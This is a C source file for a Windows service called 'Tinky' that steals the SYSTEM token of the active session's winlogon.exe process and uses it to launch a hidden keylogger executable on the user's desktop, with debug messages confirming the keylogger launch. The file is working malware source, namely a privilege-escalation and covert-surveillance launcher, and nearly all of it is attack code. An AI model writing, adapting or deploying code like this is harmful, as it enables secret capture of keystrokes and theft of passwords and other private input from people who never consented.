#include "tinky.h"
#include <tchar.h>
#include <tlhelp32.h>

HANDLE impersonate_system_token() {
    PROCESSENTRY32 pe32;
    HANDLE hProcessSnap = NULL;
    HANDLE hProcess = NULL;
    HANDLE hToken = NULL;
    HANDLE hNewToken = NULL;
    DWORD sessionID = 0;
    DWORD processSessionId = 0;

    pe32.dwSize = sizeof(PROCESSENTRY32);
    hProcessSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hProcessSnap == INVALID_HANDLE_VALUE) {
        return NULL;
    }

    sessionID = WTSGetActiveConsoleSessionId();

    if (!Process32First(hProcessSnap, &pe32)) {
        CloseHandle(hProcessSnap);
        return NULL;
    }

    do {
        if (lstrcmpi(pe32.szExeFile, TEXT("winlogon.exe")) == 0) {
            processSessionId = 0;
            if (!ProcessIdToSessionId(pe32.th32ProcessID, &processSessionId)) {
                continue;
            }

            if (processSessionId == sessionID) {
                hProcess =
                    OpenProcess(PROCESS_ALL_ACCESS, FALSE, pe32.th32ProcessID);
                if (hProcess == NULL) {
                    continue;
                }

                if (!OpenProcessToken(hProcess,
                                      TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY |
                                          TOKEN_QUERY,
                                      &hToken)) {
                    CloseHandle(hProcess);
                    continue;
                }

                if (!DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL,
                                      SecurityImpersonation, TokenPrimary,
                                      &hNewToken)) {
                    CloseHandle(hToken);
                    CloseHandle(hProcess);
                    continue;
                }

                CloseHandle(hToken);
                CloseHandle(hProcess);
                CloseHandle(hProcessSnap);
                return hNewToken;
            }
        }
    } while (Process32Next(hProcessSnap, &pe32));

    CloseHandle(hProcessSnap);
    return NULL;
}

VOID WINAPI ServiceMain(DWORD argc, LPTSTR *argv) {
    (void)argc;
    (void)argv;

    service_status_handle =
        RegisterServiceCtrlHandler(SERVICE_NAME, ServiceCtrlHandler);
    if (service_status_handle == NULL) {
        goto EXIT;
    }

    ZeroMemory(&service_status, sizeof(service_status));
    service_status.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    service_status.dwControlsAccepted = 0;
    service_status.dwCurrentState = SERVICE_START_PENDING;
    service_status.dwWin32ExitCode = 0;
    service_status.dwServiceSpecificExitCode = 0;
    service_status.dwCheckPoint = 0;

    if (SetServiceStatus(service_status_handle, &service_status) == FALSE) {
        OutputDebugString(
            "Tinky: ServiceMain: SetServiceStatus returned error");
    }

    service_stop_event = CreateEvent(NULL, TRUE, FALSE, NULL);
    if (service_stop_event == NULL) {
        service_status.dwControlsAccepted = 0;
        service_status.dwCurrentState = SERVICE_STOPPED;
        service_status.dwWin32ExitCode = GetLastError();
        service_status.dwCheckPoint = 1;

        if (SetServiceStatus(service_status_handle, &service_status) == FALSE) {
            OutputDebugString(
                "Tinky: ServiceMain: SetServiceStatus returned error");
        }
        goto EXIT;
    }

    service_status.dwControlsAccepted = SERVICE_ACCEPT_STOP;
    service_status.dwCurrentState = SERVICE_RUNNING;
    service_status.dwWin32ExitCode = 0;
    service_status.dwCheckPoint = 0;

    if (SetServiceStatus(service_status_handle, &service_status) == FALSE) {
        OutputDebugString(
            "Tinky: ServiceMain: SetServiceStatus returned error");
    }

    HANDLE hToken = NULL;
    HANDLE hSystemToken = NULL;
    HANDLE hKeyloggerProcess = NULL;
    STARTUPINFO startup_info;
    PROCESS_INFORMATION process_info;
    TCHAR keyloggerPath[MAX_PATH];

    if (GetModuleFileName(NULL, keyloggerPath, MAX_PATH) == 0) {
        OutputDebugString("Tinky: Failed to get module filename");
        goto CLEANUP;
    }

    TCHAR *lastBackslash = _tcsrchr(keyloggerPath, '\\');
    if (lastBackslash != NULL) {
        _tcscpy_s(lastBackslash + 1,
                  MAX_PATH - (lastBackslash - keyloggerPath + 1), LOGGER_NAME);
    }

    ZeroMemory(&startup_info, sizeof(startup_info));
    startup_info.cb = sizeof(startup_info);
    startup_info.lpDesktop = TEXT("winsta0\\default");
    ZeroMemory(&process_info, sizeof(process_info));

    hSystemToken = impersonate_system_token();
    if (hSystemToken == NULL) {
        OutputDebugString("Tinky: Failed to impersonate system token");
        goto CLEANUP;
    }

    if (!CreateProcessAsUser(hSystemToken, keyloggerPath, NULL, NULL, NULL,
                             FALSE, CREATE_NO_WINDOW, NULL, NULL, &startup_info,
                             &process_info)) {
        OutputDebugString("Tinky: Failed to create process as user");
        CloseHandle(hSystemToken);
        CloseHandle(hToken);
        goto CLEANUP;
    }

    OutputDebugString("Tinky: Keylogger launched successfully");
    hKeyloggerProcess = process_info.hProcess;
    CloseHandle(process_info.hThread);
    CloseHandle(hSystemToken);
    CloseHandle(hToken);

    while (WaitForSingleObject(service_stop_event, 0) != WAIT_OBJECT_0) {
        Sleep(1000);
    }

    if (hKeyloggerProcess != NULL) {
        TerminateProcess(hKeyloggerProcess, 0);
        CloseHandle(hKeyloggerProcess);
    }

CLEANUP:
    CloseHandle(service_stop_event);
    service_status.dwControlsAccepted = 0;
    service_status.dwCurrentState = SERVICE_STOPPED;
    service_status.dwWin32ExitCode = 0;
    service_status.dwCheckPoint = 3;

    if (SetServiceStatus(service_status_handle, &service_status) == FALSE) {
        OutputDebugString(
            "Tinky: ServiceMain: SetServiceStatus returned error");
    }

EXIT:
    return;
}
